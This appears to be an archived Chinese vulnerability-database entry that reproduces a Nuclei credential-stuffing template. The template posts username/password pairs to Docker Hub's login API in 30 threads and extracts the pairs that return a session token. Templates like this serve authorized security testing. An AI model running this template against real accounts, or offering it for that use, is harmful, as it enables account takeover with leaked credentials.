---
title: 'docker-hub-login-check: Docker Hub Login Check'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Docker Hub
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/credential-stuffing/cloud/docker-hub-login-check.yaml
biupoc_url: https://poc.biu.life/ti/W75N1SaldlwHi0ruMorbXDccCxdPE8GOSCnMVWoDGSwuW829O0RU7FiikZUlkW0gkaK6YuJ01Cup86wrdWA
references:
- https://nuclei-templates.com/vulnerability/dast/
- https://www.scribd.com/document/750003702/nykaa
- https://www.piwheels.org/logs/0000/1146/3624.txt
- https://github.com/projectdiscovery/nuclei-templates
- https://hub.docker.com/
- https://docs.docker.com/reference/cli/docker/login/
---

# docker-hub-login-check: Docker Hub Login Check

> 数据来源：[BiuPoC](https://poc.biu.life/ti/W75N1SaldlwHi0ruMorbXDccCxdPE8GOSCnMVWoDGSwuW829O0RU7FiikZUlkW0gkaK6YuJ01Cup86wrdWA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Docker Hub
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Checks for a valid Docker Hub account.

## PoC

```yaml
id: docker-hub-login-check

info:
  name: Docker Hub Login Check
  author: parthmalhotra,pdresearch
  severity: critical
  description: Checks for a valid Docker Hub account.
  reference:
    - https://owasp.org/www-community/attacks/Credential_stuffing
  metadata:
    max-request: 1
  tags: creds-stuffing,login-check,cloud,docker,vuln

self-contained: true

http:
  - raw:
      - |
        POST https://hub.docker.com/v2/users/login HTTP/1.1
        Host: hub.docker.com
        Content-Type: application/json

        {
          "username": "{{username}}",
          "password": "{{password}}"
        }

    threads: 30
    attack: pitchfork

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - 'token'

      - type: word
        part: header
        words:
          - 'Set-Cookie: token='

      - type: status
        status:
          - 200

    extractors:
      - type: dsl
        dsl:
          - username
          - password
# digest: 4a0a00473045022100a08cdc34053dcfc6972d083f651b031cd1682c4e0357a58afc645c4edca7323c02205748fa41cebaca373843b0e5999c4206d92eff4112ae858430abeb370311a35c:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_docker-hub-login-check-docker-hub-login-check.yaml`](../../pocs/2025/2025_docker-hub-login-check-docker-hub-login-check.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/credential-stuffing/cloud/docker-hub-login-check.yaml
- https://nuclei-templates.com/vulnerability/dast/
- https://www.scribd.com/document/750003702/nykaa
- https://www.piwheels.org/logs/0000/1146/3624.txt
- https://github.com/projectdiscovery/nuclei-templates
- https://hub.docker.com/
- https://docs.docker.com/reference/cli/docker/login/
